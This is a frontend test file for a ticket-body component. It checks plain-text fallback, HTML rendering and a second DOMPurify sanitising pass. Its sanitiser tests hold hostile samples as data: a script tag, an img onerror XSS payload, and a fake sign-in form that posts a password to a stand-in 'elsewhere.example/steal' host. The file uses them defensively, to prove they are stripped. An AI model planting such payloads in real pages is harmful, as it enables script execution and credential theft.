import { render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import TicketBody from "./TicketBody";

// Four cases, and they are the whole component: which of the two columns it
// reads, and whether the browser's own sanitiser pass is really there.
//
// Rendered bare — no router, no QueryClient, no api fake. It takes the two
// fields it reads as one prop and reaches nothing.
//
// What this file deliberately does *not* assert is that the raw `bodyHtml`
// column is never rendered: `TicketDetail` does not carry that field, so the
// mistake does not type-check and there is no code path to aim a test at. The
// type is the guard; see the docblock in `api/get-ticket.ts`.
const PLAIN_BODY = "First paragraph.\n\nSecond paragraph.";

describe("TicketBody", () => {
  it("falls back to the plain-text body when there is no HTML part", () => {
    render(<TicketBody ticket={{ body: PLAIN_BODY, bodyHtmlSanitized: null }} />);

    // `.textContent`, not a Testing Library text match: those normalise
    // whitespace, so they would pass against a version that collapsed the
    // sender's paragraphs into one line. What this cannot show is that the
    // newlines are *visible* — that is `whitespace-pre-wrap`, and jsdom does
    // no layout, so the class is asserted nowhere.
    expect(screen.getByText(/First paragraph/).textContent).toBe(PLAIN_BODY);
  });

  it("falls back to the plain-text body when the HTML part is empty", () => {
    // The case that separates a truthy check from `!== null`. The webhook
    // accepts `bodyHtml: ""` — the field is only `.optional()`, with no
    // `.min(1)` — and the sanitiser turns it into `""`, so the column really
    // can hold an empty string. Rendering it would be an empty message where a
    // plain-text one exists.
    render(<TicketBody ticket={{ body: PLAIN_BODY, bodyHtmlSanitized: "" }} />);

    expect(screen.getByText(/First paragraph/).textContent).toBe(PLAIN_BODY);
  });

  it("renders the HTML part as markup rather than as text", () => {
    render(
      <TicketBody
        ticket={{
          body: "the plain-text copy",
          bodyHtmlSanitized:
            '<p>Please see <a href="https://example.com/invoice">the invoice</a>.</p>',
        }}
      />,
    );

    // A link with a role and an href is only reachable if the string was
    // parsed as HTML. Escaped, it would be the literal text `<a href=…>` and
    // there would be no link at all.
    expect(screen.getByRole("link", { name: "the invoice" })).toHaveAttribute(
      "href",
      "https://example.com/invoice",
    );
    // And the plain-text column is not rendered beside it.
    expect(screen.queryByText("the plain-text copy")).not.toBeInTheDocument();
  });

  it("sanitises the column it was handed, in the browser, again", () => {
    // The server already ran DOMPurify over this on write. This is the
    // defence-in-depth half, and it is the only test anywhere that proves the
    // second pass exists at all: delete `DOMPurify.sanitize` from the
    // component and every other assertion in this file still passes.
    //
    // The input is what a row that reached the database by some path this
    // feature cannot see would hold — a backfill, a hand-run migration, an
    // importer written later.
    const { container } = render(
      <TicketBody
        ticket={{
          body: "plain",
          bodyHtmlSanitized:
            '<p>Hello</p><script>globalThis.pwned = true;</script>' +
            '<img src="x" onerror="globalThis.pwned = true">',
        }}
      />,
    );

    expect(screen.getByText("Hello")).toBeVisible();
    expect(container.querySelector("script")).toBeNull();
    // The image survives; the handler on it does not. Asserted as the
    // attribute rather than as behaviour, because React does not execute an
    // inline handler that arrived through dangerouslySetInnerHTML anyway — so
    // an `onerror` left in place would sit there looking harmless in jsdom and
    // fire in a real browser.
    expect(container.querySelector("img")).not.toBeNull();
    expect(container.querySelector("img")?.getAttribute("onerror")).toBeNull();
  });

  it("refuses form UI, which runs no code and is why FORBID_TAGS exists", () => {
    // The finding this list answers: `<form>` and `<input>` execute nothing, so
    // DOMPurify's defaults keep them — and rendered here that is a credential
    // prompt built from a stranger's email, on the app's own URL. Measured
    // through both passes on 2026-11-22: without `FORBID_TAGS` the markup below
    // comes out byte-identical.
    //
    // Aimed at the *render* pass deliberately. The write pass has its own spec
    // in `e2e/tickets-api-detail.spec.ts`, and the two are not interchangeable:
    // a column written before this list existed — or by any path the write pass
    // never ran on — still reaches this component, and this is the only thing
    // in front of it.
    const { container } = render(
      <TicketBody
        ticket={{
          body: "plain",
          bodyHtmlSanitized:
            '<form action="https://elsewhere.example/steal" method="post">' +
            '<fieldset><legend>Sign in</legend><label>Password</label>' +
            '<input name="password" type="password"><button>Verify</button>' +
            "</fieldset></form><dialog open>x</dialog><p>Real message</p>",
        }}
      />,
    );

    for (const tag of [
      "form",
      "input",
      "button",
      "fieldset",
      "legend",
      "label",
      "dialog",
    ]) {
      expect(container.querySelector(tag)).toBeNull();
    }
    // And the ordinary markup beside it is untouched, which is what fails if
    // somebody widens the list into stripping everything.
    expect(screen.getByText("Real message")).toBeVisible();
  });
});
